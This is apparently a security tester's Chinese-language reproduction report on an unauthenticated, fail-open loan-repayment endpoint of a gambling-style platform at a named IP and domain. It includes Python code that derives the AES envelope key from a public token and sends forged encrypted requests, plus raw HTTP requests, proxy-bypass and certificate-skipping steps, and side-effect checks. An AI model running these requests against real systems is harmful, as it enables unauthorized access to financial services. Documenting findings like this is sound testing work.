# yuebao/loan/user/repay 无身份门 + 无条件回 code:1「返回成功」（siteCode 1386）

## 0. 结论

`POST /hall/api/yuebao/loan/user/repay?siteCode=<n>` 是**还款写语义**接口，在 siteCode 1386 实例上：

- 零凭据可达（token 头整字段不发送、无 Cookie）——即未挂身份门；
- 对**任意能被 chipher 信封解开的 JSON 对象**恒回 `200 / 88B {"code":1,"msg":"返回成功"}`；
- 虚构的 `loanId` 通过；连 `loanId` 字段都不存在的无关 DTO 也通过 —— 说明「成功」与还款动作完全无关，是 fail-open 错误断言；
- 本实例借贷业务 `switch=close`，未观测到任何落库或状态变更 ⇒ 危害止于错误断言，**low**。

## 1. 前置条件

1. 直连目标（`requests.Session().trust_env=False` 或 `curl --noproxy '*'`；走平台抓包代理会 TLS 失败或改写请求）。
2. 零账号、零 Cookie；`token` 请求头**整字段不发送**（不填空值、不填随机值）。
3. 固定头族：

```http
siteCode: 1386
currency: CNY
language: zh
domain: a13g05s9.gbhhdjsym071508.cc
platformType: 5
x-data-mode: chipher
content-type: text/plain
Host: a13g05s9.gbhhdjsym071508.cc
```

4. 串行 ≥0.8s/发。

## 2. 信道：chipher

- 算法：AES-128-CBC / **ZeroPadding**（尾部 `\x00`，解密后 rstrip）
- `k1 = md5(gtoken + md5(gtoken)).hexdigest()[2:18]`
- `gtoken` 由零凭据接口公开下发：`GET /hall/api/gohal/getSysInfo?siteCode=1386` → `data.token`
- `IV = 5421698523412578`
- 请求体：裸 base64（无额外包装）

> 同族其他 siteCode 有 PKCS7 的样本；解码前先按 ZeroPadding 处理，解不出再试 PKCS7。

```python
import base64, hashlib, json, requests
from Crypto.Cipher import AES

BASE = "https://146.103.79.17"
HOST = "a13g05s9.gbhhdjsym071508.cc"
SC   = "1386"
IV   = b"5421698523412578"

s = requests.Session()
s.trust_env = False          # 必须直连

def gt():
    r = s.get(f"{BASE}/hall/api/gohal/getSysInfo?siteCode={SC}",
              headers={"Host": HOST}, verify=False, timeout=20)
    return r.json()["data"]["token"]

def k1(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(key, obj):
    d = json.dumps(obj, separators=(",", ":")).encode()
    d += b"\x00" * (16 - len(d) % 16)
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(d)).decode()

def dec(key, b64):
    pt = AES.new(key, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64))
    return pt.rstrip(b"\x00").decode(errors="replace")

H = {"Host": HOST, "siteCode": SC, "currency": "CNY", "language": "zh",
     "domain": HOST, "platformType": "5",
     "x-data-mode": "chipher", "content-type": "text/plain"}

def post(path, payload, key, raw=False):
    body = payload if raw else enc(key, payload)
    r = s.post(f"{BASE}{path}?siteCode={SC}", headers=H, data=body, verify=False, timeout=20)
    return r.status_code, len(r.content), r.headers.get("X-Env-Go-Biz-Yuebao-Server"), r.text

tok = gt(); K = k1(tok)
print("k1 =", K.decode())
```

## 3. 复现步骤（三发必须成组，缺一组结论不成立）

**① 主判据：虚构 loanId**

```http
POST /hall/api/yuebao/loan/user/repay?siteCode=1386 HTTP/1.1
（头族见上，无 token 头）

body = base64(AES128CBC-ZeroPad({"loanId":999999999,"amount":1,"repayAmount":1}))
```

→ `HTTP 200 / 88B`，响应头 `X-Env-Go-Biz-Yuebao-Server: 0` + `X-Env-Go-Biz-Member-Center-V2: 0`，解出：

```json
{"code":1,"msg":"返回成功","time":1794538103}
```

`loanId=999999999` 是自造的、必然不存在的贷款编号。

**② 决定性对照一：完全无关 DTO**

```json
{"qaRnd":"qa128846"}      // 连 loanId 字段都没有
```

→ `200 / 88B`，同样 `{"code":1,"msg":"返回成功"}`（仅 time 不同，逐字节同构）。
⇒ 服务端既不要求 loanId，也不校验它，该「成功」与还款动作无关。

**③ 决定性对照二：信封层确实生效**

```text
body = 明文 "{}"                       → 200 / 74B {"errorCode":41089999,"code":9999,"msg":"参数有误"}
body = "@@@not-base64-qa128846@@@"     → 200 / 74B 同上
```

⇒ 只要能解出任意 JSON 对象就回「成功」，74B/41089999 与 88B/code:1 明确分叉，说明 88B 出自 yuebao handler 的真实成功分支，**不是**统一拦截伪造的 200。

**④ 副作用核查（每一发都必须做）**

repay 前后各发一次：

```http
POST /hall/api/yuebao/loan/record/list?siteCode=1386
body = base64(AES128CBC-ZeroPad({}))
```

→ 两次均 `200 / 172B`

```json
{"code":1,"data":{"totalCount":0,"list":[],"summary":{"applicationLoanAmount":"0"}}}
```

逐字节相同 ⇒ 无落库、无状态变更。

`GET /hall/api/yuebao/loan/setting/get` → 200/1964B，解出站点配置 `switch=close`（借贷业务未启用）。

## 4. 判据速查

| 观察 | 判定 |
|---|---|
| 200 / 88B，解出 `{"code":1,"msg":"返回成功"}` | yuebao handler 成功分支 = **无条件成功**（fail-open） |
| 200 / 74B，`{"errorCode":41089999,"code":9999,"msg":"参数有误"}` | 未通过信封/参数层，**不代表**端点是安全的 |
| repay 后 record/list 的 totalCount / applicationLoanAmount 出现非零 | 存在真实落库，**升级** |
| repay 回 41080 / 6509000002 | 该实例挂了试玩身份门 / 服务关闭门，与本文分叉，需重新判定 |

## 5. 证伪条件

1. 若 repay 对 `{"qaRnd":…}` 回落 74B/41089999 或任一业务错误码 → 「无条件成功」判断错。
2. 若 repay 后 record/list 的 totalCount 或 summary.applicationLoanAmount 出现非零变化 → 存在真实落库，需升级。
3. 若同一 loanId 第二次提交出现「已还款」类文案 → 说明确有状态校验，应降级为纯回显问题。

本轮三条均不满足。

## 6. 与同族实例的关系（横向比对）

- **kb#640（siteCode 3723）**：同族 `user/repay` 对 6 种单号形态（含 PROBE 占位串）恒回 `9999 参数有误`，仅空数组退化为 no-op `code:1`；当时判「门挂载结构性缺陷、实际利用判死」，并在第 9 节留下升级条件「若 repay 对非本上下文的 loanOrderNo 也回 code:1 则升级为单据归属校验缺失」。
- **本实例（siteCode 1386）**：正是该升级条件的命中形态 —— 任意可解 JSON（含虚构 loanId、含无 loanId 的 DTO）均回 `code:1`。但仍**无任何落库证据**，故性质仍是「错误断言」而非可利用的资金写入通道。
- 比对时注意字段契约不同：3723 侧真实字段为 `repayRecordOrderNoList`，1386 侧为 `loanId/amount/repayAmount`。换站点先摸真实 DTO。

## 7. 失败时的常见原因

- **全部 404 / SPA 壳**：打到了主站前端域。必须打响应带 `x-env-go-biz-*` 头的同后端网关，路径前缀 `/hall/api/*`。
- **响应不是 base64 / 解出乱码**：k1 算错（`md5(token + md5(token))` 取 `[2:18]`，两次 md5 顺序不能反）、用了别的 siteCode 的 token、或漏了 `x-data-mode: chipher`。
- **报 41080 / 6509000002**：该实例的试玩身份门或借款服务关闭门生效，与本文矩阵分叉。
- **经代理后零到达 / TLS EOF**：平台 mitm 代理对该族域名常失效，务必关代理直连。
- **只看 HTTP 200 + code:1 就下结论**：错误。必须解出明文，并用无关 DTO + 明文对照 + 副作用核查三件套交叉验证。